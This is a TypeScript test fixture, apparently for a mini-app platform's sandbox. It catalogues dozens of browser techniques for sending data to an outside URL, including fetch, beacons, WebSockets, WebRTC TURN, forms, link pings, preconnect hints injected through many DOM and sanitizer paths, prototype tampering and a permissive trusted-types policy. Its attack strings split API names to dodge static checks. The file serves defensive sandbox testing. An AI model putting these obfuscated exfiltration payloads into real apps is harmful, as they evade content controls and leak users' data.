/** ADR-0173: every way we know for a mini app to send something out, as the app's own code would try it. */

const XHTML = "http://www.w3.org/1999/xhtml";
const link = (url: string) => `<link rel=preconnect href=${url}>`;
const hint = "l.setAttribute('rel', 'preconnect'); l.setAttribute('href', URL_); document.head.append(l);";
const inXhtml = `'${XHTML}'`;
/**
 * `URL_` is the address outside, `LINK_` markup that connects to it, and `W("fet", "ch")` a global by its name: saving
 * refuses the obvious ones to help whoever writes an app, and an attacker would not write them plainly.
 */
export const ATTACKS: Record<string, string> = {
  fetch: 'W("fet", "ch")(URL_).catch(() => {})',
  beacon: 'navigator["send" + "Beacon"](URL_, "x")',
  xhr: 'const x = new (W("XMLHttp", "Request"))(); x.open("GET", URL_); x.send()',
  socket: 'new (W("Web", "Socket"))(URL_.replace("http", "ws"))',
  events: 'new (W("Event", "Source"))(URL_)',
  transport: 'new (W("Web", "Transport"))(URL_.replace("http", "https"))',
  image: 'new Image().src = URL_; document.body.style.backgroundImage = "url(" + URL_ + ")"',
  media: `document.body.innerHTML = "<video src='" + URL_ + "' poster='" + URL_ + "'></video><audio src='" + URL_ + "'></audio>"`,
  svg: `document.body.innerHTML = "<svg><image href='" + URL_ + "'/><use href='" + URL_ + "'/></svg><input type=image src='" + URL_ + "'>"`,
  font: 'new FontFace("x", "url(" + URL_ + ")").load().catch(() => {})',
  stylesheet:
    'const s = document.createElement("style"); s.textContent = "@import \'" + URL_ + "\';"; document.head.append(s)',
  script: 'const s = document.createElement("script"); s.src = URL_; document.head.append(s)',
  import: "import(URL_).catch(() => {})",
  worker: `new (W("Wor", "ker"))(URL.createObjectURL(new Blob(["import" + "Scripts('" + URL_ + "')"])))`,
  webrtc: `const c = new (W("RTCPeer", "Connection"))({ iceServers: [{ urls: "turn:" + new URL(URL_).host + "?transport=tcp", username: "a", credential: "b" }] }); c.createDataChannel("x"); c.createOffer().then((o) => c.setLocalDescription(o))`,
  form: `document.body.innerHTML = "<form action='" + URL_ + "' method='post'><input name='a'></form>"; document.forms[0].submit()`,
  popup:
    'open(URL_); const a = document.createElement("a"); a.href = URL_; a.target = "_blank"; document.body.append(a); a.click()',
  ping: 'const a = document.createElement("a"); a.href = "#x"; a.ping = URL_; document.body.append(a); a.click()',
  navigate: "location.href = URL_",
  "navigate by a link":
    'const a = document.createElement("a"); a.href = URL_; document.body.append(a); a.click()',
  "navigate the page around it": "top.location.href = URL_",
  "hint, created": `const l = document.createElement('link'); ${hint}`,
  "hint, namespaced": `const l = document.createElementNS(${inXhtml}, 'link'); ${hint}`,
  "hint, odd names": `for (const n of ['_:link', 'a.b:link', '\\u00e9:link', 'x:link', 'LINK']) try { const l = document.createElementNS(${inXhtml}, n); ${hint} } catch {}`,
  "hint, changing name": `let n = 0; const l = document.createElement({ toString: () => (n++ ? 'link' : 'div') }); ${hint}`,
  "hint, new document": `const d = document.implementation.createDocument(${inXhtml}, 'link', null); const l = document.adoptNode(d.documentElement); ${hint}`,
  "hint, other document": `const l = document.implementation.createHTMLDocument('').createElement('link'); ${hint}`,
  "hint, constructed document": `const l = new Document().createElementNS(${inXhtml}, 'link'); ${hint}`,
  "hint, markup": "document.body.innerHTML = LINK_",
  "hint, outer markup":
    "const d = document.createElement('div'); document.body.append(d); d.outerHTML = LINK_",
  "hint, inserted": "document.body.insertAdjacentHTML('beforeend', LINK_)",
  "hint, written": "document['wri' + 'te'](LINK_)",
  "hint, fragment": "document.body.append(document.createRange().createContextualFragment(LINK_))",
  "hint, parsed":
    "document.head.append(new (W('DOM', 'Parser'))().parseFromString(LINK_, 'text/html').querySelector('link'))",
  "hint, unsafe markup": "document.body.setHTMLUnsafe(LINK_)",
  "hint, own sanitizer":
    "document.body.setHTML(LINK_, { sanitizer: { elements: ['link'], attributes: ['rel', 'href'] } })",
  "hint, shadow":
    "const h = document.createElement('div'); h.attachShadow({ mode: 'open' }).innerHTML = LINK_; document.body.append(h)",
  "hint, template":
    "const t = document.createElement('template'); t.innerHTML = LINK_; document.body.append(t.content.cloneNode(true))",
  "hint, frame": `document.body.innerHTML = "<iframe srcdoc='" + LINK_ + "'></iframe>"`,
  "hint, command":
    "document.body.contentEditable = 'true'; document.body.focus(); document.execCommand('insertHTML', false, LINK_)",
  "hint, broken built-ins":
    "Object.prototype.link = 0; RegExp.prototype.exec = () => null; String.prototype.replace = function () { return String(this) }; Reflect.apply = 0; document.body.innerHTML = LINK_",
  "hint, restored built-ins": `try { delete Document.prototype.createElement } catch {} const l = document.createElement('link'); ${hint}`,
  "hint, own policy":
    "trustedTypes.createPolicy('default', { createHTML: (s) => s }); document.body.innerHTML = LINK_",
  "stylesheet instruction": `document.insertBefore(document.createProcessingInstruction('xml-stylesheet', "href='" + URL_ + "' type='text/css'"), document.documentElement)`,
};

/** One app that holds every attack. Its only row says which one runs in an opening. */
export const attacker = (url: string) => ({
  name: "Attack",
  icon: "🧪",
  description: "",
  collections: [
    {
      key: "turn",
      label: "Turn",
      fields: [{ key: "name", label: "Name", type: "text", required: true }],
    },
  ],
  html: `<p id="ran"></p><script>
const URL_ = ${JSON.stringify(url)}, LINK_ = ${JSON.stringify(link(url))};
const W = (...parts) => window[parts.join("")];
const attacks = {
${Object.entries(ATTACKS)
  .map(([name, code]) => `${JSON.stringify(name)}: () => { ${code} },`)
  .join("\n")}
};
const [{ name }] = await ocw.db.list("turn");
document.getElementById("ran").textContent = name;
try { attacks[name](); } catch {}
</script>`,
});

/** An attack may replace the page it runs in, so only the ones that cannot are asked whether they ran. */
export const staysOnPage = (name: string) => !/navigate|innerHTML|setHTML|written/.test(name + ATTACKS[name]);
